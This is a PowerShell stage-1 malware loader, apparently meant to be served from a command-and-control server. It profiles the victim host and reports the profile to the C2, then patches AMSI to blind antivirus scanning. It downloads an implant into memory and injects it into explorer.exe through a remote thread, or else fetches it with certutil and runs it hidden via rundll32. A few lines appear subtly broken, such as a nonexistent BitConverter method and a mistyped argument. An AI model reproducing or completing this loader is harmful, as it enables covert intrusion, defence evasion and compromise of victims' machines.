# s1.ps1 — stage-1 gatekeeper (served by C2, executed via iex(irm ...))
#
# Design notes:
#  - The posture section uses cmdlets only so it also runs under Constrained
#    Language Mode. No .NET type instantiation before the FullLanguage branch.
#  - Path A (FullLanguage + HVCI off): self-patch AMSI, download implant in
#    memory (zero disk writes), reflectively load it into explorer.exe and
#    start a remote thread at its entry point. PowerShell then exits cleanly.
#  - Path B (CLM or HVCI on): certutil fetch to %TEMP% + rundll32 proxy exec.
#    The implant deletes its own file after init (see implant.c).
param(
    [switch]$PostureOnly,
    [string]$C2 = 'http://127.0.0.1:8443'   # <- replace with field C2 URL
)

$ErrorActionPreference = 'SilentlyContinue'

# ---------------------------------------------------------------- posture ---
function Get-HostId {
    try { (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography').MachineGuid }
    catch { $env:COMPUTERNAME + '_' + $env:USERNAME }
}

$hostId   = Get-HostId
$langMode = $ExecutionContext.SessionState.LanguageMode.ToString()

$isAdmin = $false
try { & net session 2>$null | Out-Null; if ($LASTEXITCODE -eq 0) { $isAdmin = $true } } catch {}

$hveci = $false
try {
    $dg = Get-CimInstance Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard
    if ($dg.SecurityFeatures -band 16) { $hveci = $true }
} catch {}

$asrCount = 0
try {
    $p = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Attack Surface Reduction Rules'
    $asrCount = @($p.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' }).Count
} catch {}

$defenderOn = $false
try {
    $svc = Get-CimInstance Win32_Service -Filter "Name='WinDefend'"
    if ($svc.State -eq 'Running') { $defenderOn = $true }
} catch {}

$posture = @{ id=$hostId; lang=$langMode; admin=$isAdmin; hvci=$hveci; asr=$asrCount; def=$defenderOn; os=$env:OS } | ConvertTo-Json -Compress
try { Invoke-RestMethod -Uri ($C2 + '/posture') -Method Post -Body $posture -ContentType 'application/json' -TimeoutSec 8 | Out-Null } catch {}

if ($PostureOnly) { Write-Output ("POSTURE " + $posture); exit 0 }

# ------------------------------------------------------------------ paths ---
if (($langMode -eq 'FullLanguage') -and (-not $hveci)) {
    # ---------------- PATH A: reflective load into explorer.exe -------------
    try {
        Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class W32 {
  [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(int a, bool b, int pid);
  [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr p, IntPtr a, UIntPtr s, int t, int pr);
  [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr p, IntPtr a, byte[] b, UIntPtr n, IntPtr w);
  [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr p, IntPtr sa, UIntPtr ss, IntPtr start, IntPtr param, int f, out uint tid);
  [DllImport("kernel32.dll", CharSet=CharSet.Ansi)] public static extern IntPtr GetModuleHandleA(string n);
  [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr m, string p);
  [DllImport("kernel32.dll", EntryPoint="GetProcAddress")] public static extern IntPtr GetProcAddressByOrdinal(IntPtr m, ushort o);
  [DllImport("kernel32.dll")] public static extern IntPtr VirtualProtect(IntPtr a, UIntPtr s, int np, out int op);
  [DllImport("kernel32.dll")] public static extern bool VirtualProtectEx(IntPtr proc, IntPtr a, UIntPtr s, int np, out int op);
  [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@ | Out-Null

        # --- AMSI self-patch (classic; see README for the stealth tradeoff) --
        try {
            $hAmsi = [W32]::GetModuleHandleA('amsi.dll')
            if ($hAmsi -ne [IntPtr]::Zero) {
                $pScan = [W32]::GetProcAddress($hAmsi, 'AmsiScanBuffer')
                if ($pScan -ne [IntPtr]::Zero) {
                    $oldProt = 0
                    [void][W32]::VirtualProtect($pScan, [UIntPtr]::new(16), 0x40, [ref]$oldProt)
                    $b = New-Object byte[] 1; $b[0] = 0xC3   # ret
                    [void][W32]::WriteProcessMemory([IntPtr]::new(-1), $pScan, $b, [UIntPtr]::new(1), [IntPtr]::Zero)
                    [void][W32]::VirtualProtect($pScan, [UIntPtr]::new(16), $oldProt, [ref]$oldProt)
                }
            }
        } catch {}

        # --- fetch implant fully in memory (no disk artifacts) --------------
        $img = (New-Object Net.WebClient).DownloadData($C2 + '/implant.bin')
        if (-not $img -or $img.Length -lt 0x100) { exit 1 }

        # --- minimal PE32+ parser -------------------------------------------
        function U16([byte[]]$b, [int]$o) { [BitConverter]::ToUInt16($b, $o) }
        function U32([byte[]]$b, [int]$o) { [BitConverter]::ToUInt32($b, $o) }

        $eLfanew = U32 $img 0x3C
        if ([Text.Encoding]::ASCII.GetString($img, $eLfanew, 2) -ne 'PE') { exit 1 }
        $coff   = $eLfanew + 4
        $nSec   = U16 $coff 2
        $optH   = $coff + 20
        if (U16 $optH 0 -ne 0x20B) { exit 1 }          # PE32+ only
        $epRva     = U32 $img ($optH + 16)
        $imageBase = [BitConverter]::ToUInt64($img, $optH + 24)
        $sizeImage = U32 $img ($optH + 56)
        $impRva    = U32 $img ($optH + 104)            # import directory RVA

        # --- target: explorer.exe (signed MS host, user context) -------------
        $expl = Get-Process -Name explorer | Select-Object -First 1
        if (-not $expl) { exit 2 }
        $hProc = [W32]::OpenProcess(0x1F0FFF, $false, $expl.Id)
        if ($hProc -eq [IntPtr]::Zero) { exit 3 }

        # --- allocate + write image ------------------------------------------
        $alloc = [W32]::VirtualAllocEx($hProc, [IntPtr]$imageBase, [UIntPtr]::new($sizeImage), 0x3000, 0x40)
        if ($alloc -eq [IntPtr]::Zero) {
            $alloc = [W32]::VirtualAllocEx($hProc, [IntPtr]::Zero, [UIntPtr]::new($sizeImage), 0x3000, 0x40)
        }
        if ($alloc -eq [IntPtr]::Zero) { [void][W32]::CloseHandle($hProc); exit 4 }

        $off = 0; $written = 0
        while ($written -lt $img.Length) {
            $chunk = [Math]::Min(65536, $img.Length - $written)
            $part  = New-Object byte[] $chunk
            [Array]::Copy($img, $written, $part, 0, $chunk)
            [void][W32]::WriteProcessMemory($hProc, [IntPtr]([uint64]$alloc + $off), $part, [UIntPtr]::new($chunk), [IntPtr]::Zero)
            $off += $chunk; $written += $chunk
        }

        # --- per-section protection + zero gaps ------------------------------
        $secTbl = $optH + (U16 $coff 16)
        for ($i = 0; $i -lt $nSec; $i++) {
            $s   = $secTbl + ($i * 40)
            $va  = U32 $img $s
            $vsz = U32 $img ($s + 8)
            $rsz = U32 $img ($s + 16)
            $chr = U32 $img ($s + 36)
            if ($rsz -gt 0) {
                $prot = 0x4; if ($chr -band 0x2000) { $prot = 0x20 }   # RW or RX
                $op = 0
                [void][W32]::VirtualProtectEx($hProc, [IntPtr]([uint64]$alloc + $va), [UIntPtr]::new($rsz), $prot, [ref]$op)
            }
            if ($vsz -gt $rsz) {
                $gap = New-Object byte[] ($vsz - $rsz)
                [void][W32]::WriteProcessMemory($hProc, [IntPtr]([uint64]$alloc + $va + $rsz), $gap, [UIntPtr]::new($gap.Length), [IntPtr]::Zero)
            }
        }

        # --- import fixups ----------------------------------------------------
        if ($impRva -ne 0) {
            $d = $impRva
            while ($true) {
                $nameRva   = U32 $img ($d + 12)
                $thunkRva  = [int64](U32 $img $d); if (U32 $img ($d + 16) -ne 0) { $thunkRva = U32 $img ($d + 16) }
                if (($nameRva -eq 0) -and ($thunkRva -eq 0)) { break }
                $nmLen = 0
                while ($img[$nameRva + $nmLen] -ne 0) { $nmLen++ }
                $modName = [Text.Encoding]::ASCII.GetString($img, $nameRva, $nmLen)
                $hMod = [W32]::GetModuleHandleA($modName)
                if ($hMod -ne [IntPtr]::Zero) {
                    $t = $thunkRva
                    while ($true) {
                        $entry = [BitConverter]::ToUInt64($img, $t)
                        if ($entry -eq 0) { break }
                        $addr = [IntPtr]::Zero
                        if (($entry -band 0x8000000000000000) -ne 0) {
                            $addr = [W32]::GetProcAddressByOrdinal($hMod, [uint16]($entry -band 0xFFFF))
                        } else {
                            $fnLen = 0
                            while ($img[$entry + $fnLen] -ne 0) { $fnLen++ }
                            $fnName = [Text.Encoding]::ASCII.GetString($img, [int]$entry, $fnLen)
                            $addr = [W32]::GetProcAddress($hMod, $fnName)
                        }
                        if ($addr -ne [IntPtr]::Zero) {
                            $bytes8 = New-Object byte[] 8
                            [BitConverter]::CopyToBytes([uint64]$addr).CopyTo($bytes8, 0)
                            [void][W32]::WriteProcessMemory($hProc, [IntPtr]([uint64]$alloc + $t), $bytes8, [UIntPtr]::new(8), [IntPtr]::Zero)
                        }
                        $t += 8
                    }
                }
                $d += 20
            }
        }

        # --- resolve ReflectiveEntry from the export directory ------------------
        # The DLL's PE entry point is DllMain (a no-op for us); we must start the
        # remote thread at ImplantRun. s1.ps1 passes the mapped base as lpParam.
        $startRva = $epRva; $threadParam = [IntPtr]::Zero
        $expRva = U32 $img ($optH + 96)   # data directory 0 = exports
        if ($expRva -ne 0) {
            $nNames   = U32 $img ($expRva + 24)
            $namesRva = U32 $img ($expRva + 32)
            $funcsRva = U32 $img ($expRva + 28)
            $ordsRva  = U32 $img ($expRva + 36)
            for ($i = 0; $i -lt $nNames; $i++) {
                $nameRva = U32 $img ($namesRva + $i * 4)
                $ln = 0
                while ($img[$nameRva + $ln] -ne 0) { $ln++ }
                if ([Text.Encoding]::ASCII.GetString($img, [int]$nameRva, $ln) -eq 'ReflectiveEntry') {
                    $ordIdx   = U16 $img ($ordsRva + $i * 2)
                    $startRva = U32 $img ($funcsRva + $ordIdx * 4)
                    $threadParam = [IntPtr]([uint64]$alloc)
                    break
                }
            }
        }

        # --- go ----------------------------------------------------------------
        $tid = 0
        $hThread = [W32]::CreateRemoteThread($hProc, [IntPtr]::Zero, [UIntPtr]::Zero, [IntPtr]([uint64]$alloc + $startRva), $threadParam, 0, [ref]$tid)
        if ($hThread -ne [IntPtr]::Zero) { [void][W32]::CloseHandle($hThread) }
        [void][W32]::CloseHandle($hProc)
    } catch {}
} else {
    # ---------------- PATH B: certutil + rundll32 (CLM / HVCI targets) -------
    try {
        $tmp = Join-Path $env:TEMP ((Get-Random -Maximum 90000) + '10000' + '.dat')
        & certutil -urlcache -split -f ($C2 + '/implant.bin') $tmp | Out-Null
        if (Test-Path $tmp) {
            Start-Process -FilePath 'rundll32.exe' -ArgumentList "$tmp,1" -WindowStyle Hidden
        }
    } catch {}
}

exit 0
